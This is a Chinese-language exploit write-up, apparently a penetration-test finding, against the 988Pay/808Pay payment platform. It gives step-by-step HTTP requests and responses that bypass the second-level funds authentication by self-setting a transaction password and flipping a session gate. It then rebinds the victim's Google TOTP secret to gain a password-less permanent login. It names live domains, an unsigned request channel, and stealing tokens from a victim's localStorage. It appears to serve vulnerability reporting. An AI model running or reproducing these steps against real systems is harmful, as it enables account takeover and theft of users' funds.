# 988Pay/808Pay mms 资金二级认证(10007) 自助绕过 + Google 动态码重绑账号接管

## 本质
「二级认证」只是 mms-service 里的一个会话状态位，不是真正的第二因子：
- 交易密码可由当前会话自助首次设置（无短信/人脸/原密码）→ 已设置后 14001；
- 校验接口 POST /account/verification 只比对交易密码，service 名由客户端自选且无白名单（但按精确名匹配）；
- 通过后闸门状态位翻转，10007 消失，资金端点前移到「实名」等业务闸门；
- 对绑了 Google 动态码的账号，过闸后可 rebind TOTP，再用自生成 TOTP 经 dynamicCodeLogin 独立登录 → 永久接管。
- 状态位是**会话级**的：新 token（含 dynamicCodeLogin 换出的）又要重过一次 verification。

## 前置
1. 一条有效会员 Bearer access_token（自助注册 /api/v1/auth/mms/register 或从受害者 localStorage「ACCESS-TOKEN」获取）。
2. 目标账号 isSetPassword=false（存量未设交易密码账号直接可利用）。
3. 请求通道三选一：
   - a) 站内 /svc ECDH-HKDF/AES-256-GCM 信封（/key/v3/get 取 P-256 JWK；头 X-Encrypt-Ver: 3）；
   - b) 同系部分节点 80/8080 明文可直连；
   - c) 无前缀线路域（signalset.zhuhfu.com 一类）：path 段 AES-GCM 加密 + **body 明文 JSON** + 任意 X-Encrypt-Signature 头即受理；最省事。
4. 有系统代理必须 --noproxy '*' / requests trust_env=False。

## 步骤（资金面）
```
# ① 自助设置交易密码（无任何二次要素）
POST /api/v1/mms/front/account/fund_password   {"password":"131313"}
Authorization: Bearer <member token>
=> 200 {"code":0,"msg":"操作成功","data":null}
GET /api/v1/mms/front/account/info             => "isSetPassword":true

# ② 基线：资金动作被二级认证挡
POST /api/v1/mms/front/payment/transfer        {"receiveAccount":"<addr>","amount":1}
=> 403 {"code":10007,"msg":"未能通过二级认证","data":null}

# ③ 置为已通过（service 客户端自选，精确名匹配）
POST /api/v1/mms/front/account/verification
{"password":"131313","service":"MMS_PAY_TRANSFER"}
=> 200 {"code":0,"msg":"操作成功","data":true}
#    错密码 => 500 {"code":15001,"msg":"交易密码错误,还可以尝试4次,超出将锁定"}

# ④ 复打资金端点：10007 消失
POST /api/v1/mms/front/payment/transfer        同一体
=> 500 {"code":15001,"msg":"请先实名再充值"}     # 原 10007
POST /api/v1/mms/front/account/verification {"password":"131313","service":"MMS_VIRTUAL_WITHDRAW"} => 200 data:true
POST /api/v1/mms/front/virtual/withdraw {"currency":"USDT","receiveAddr":"<addr>","amount":1}
=> 500 {"code":14001,"msg":"请先实名再进行操作"}  # 原 10007
```

service 实测生效值：MMS_PAY_TRANSFER / MMS_PAY_CONFIRM / MMS_VIRTUAL_WITHDRAW /
MMS_VIRTUAL_EXCHANGE / MMS_UPDATE_GOOGLEKEY

service 无白名单的证据（初判会误判）：service=ZZBOGUS_XYZ / mms_pay_transfer /
MMS_WITHDRAW 均返回 200 data:true，但对应业务端点闸门不动 → 返回 data:true 不代表过闸，
必须以「业务端点 10007 是否消失」为判据。
实名类 service 无效：MMS_IDCARD_VERIFIED / MMS_REAL_NAME 对 member/wallet_addr(14001)、
pay_method/save(14019) 均不起作用，实名闸不能用 verification 绕。

## 升级：Google 动态码重绑 → 仅 TOTP 换完整会话
```
# 新会话直接绑被挡
POST /api/v1/mms/front/member/google_key {"key":"<自生成 base32 secret>"}
=> 403 {"code":10007,"msg":"未能通过二级认证"}

# 用交易密码过 MMS_UPDATE_GOOGLEKEY 闸（动态码/短信/邮箱全空）
POST /api/v1/mms/front/account/verification
{"password":"246810","code":"","smsCode":"","emailCode":"","service":"MMS_UPDATE_GOOGLEKEY"}
=> 200 {"code":0,"data":true}

# 重发同一 key 绑定成功
POST /api/v1/mms/front/member/google_key {"key":"<same>"}
=> 200 {"code":0,"msg":"操作成功","data":null}

# 仅凭自生成 TOTP 登录，无需登录口令
POST /api/v1/auth/mms/dynamicCodeLogin
{"username":"<member>","deviceId":"<random 32hex>","captchaId":"x","dynamicCode":"<TOTP>"}
=> 200 {"code":0,"data":{"access_token":"<token>"}}

# 新 token 验活
GET /api/v1/mms/front/account/info  或  /api/v1/mms/front/member/devices
Authorization: Bearer <new token>
=> 200（devices 为真实设备记录，len≈14570）

# 原持有者动态码被顶掉
旧 secret 的 TOTP 登录 => 500 {"code":12012,"msg":"无效动态码"}

# 注意：新 token 下再打 transfer 又回 10007 → 会话级状态，需重做 verification
```

## 阴性对照（避免误判）
对 transfer 逐字段追加 fundPassword / tradePassword / tradePass / payPwd / payPassword /
fundPwd / fund_password / tradePwd / password / payPass / dynamicCode / googleCode / otp /
gaCode / verifyCode / smsCode / approveToken / secondToken / secondaryAuthCode / authCode
（错值或 123456）→ 全部逐字 403 {"code":10007}，零差分。
说明 10007 不由字段触发，只由会话状态位控制；不要走「塞字段过闸」的死路。

金额侧边界：amount=0 或负数被 400「付款金额不能小于0」先行拒绝；account/info 的 balance
在测试中全程 0.0，未发生任何资金变动（资金面结论只能写到「闸门失效」，不得写成已搬空）。

## 影响
- 会话被盗 → 验证者自我解除资金二次认证 → 对已实名会员直达 transfer/withdraw/confirm/exchange。
- 配合 Google 动态码重绑：短期 token 升级为永久账号接管（原持有者 TOTP 立即失效）。
- 未实名账号：解闸后前移到 15001/14001/14019 实名门，不直接造成资金转移 —— 报告按
  「二级认证机制失效 + 2FA 可自助重绑 + 免口令持久会话」定性，避免夸大。
- 会话归属校验正常（A 会话 bind 的 key 只能登 A），无横向，属当前会话自身权限提升。

## 二次复验（2026-11-19，task#36 / finding 774，另一前门 ps.dckjwang.cn）
同源实现、跨前门零漂移；新增确认：
1. 第三条通道可用：808 无前缀线路域（signalset.zhuhfu.com 等），path AES-GCM 加密 +
   明文 JSON body + 随机 X-Encrypt-Signature 即被受理（签名不校验）。这是同系最省事的直打方式。
2. service 精确名匹配/无白名单（见上）。
3. 状态位是会话级：dynamicCodeLogin 换出的新 token 打 transfer 又回 10007。
4. 实名闸不可绕（MMS_IDCARD_VERIFIED / MMS_REAL_NAME 对 14001/14019 无效）。
5. 金额 0/负被 400 前置拒绝，balance 全程 0.0。